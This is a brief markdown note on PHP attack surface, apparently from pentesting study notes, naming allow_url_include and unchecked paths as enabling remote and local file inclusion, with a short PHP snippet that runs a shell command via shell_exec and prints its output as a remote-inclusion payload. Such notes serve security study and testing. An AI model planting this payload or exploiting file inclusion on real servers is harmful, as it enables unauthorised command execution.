# PHP

## Vulnerable Configs
* `allow_url_include` allows remote file inclusion.

## Vulnerable PHP
* Unchecked paths in php allow for local file inclusion.
* Remote file inclusion can be used to run PHP.
```
<?php
$output = shell_exec('id');
echo "<pre>$output</pre>";
?>
```
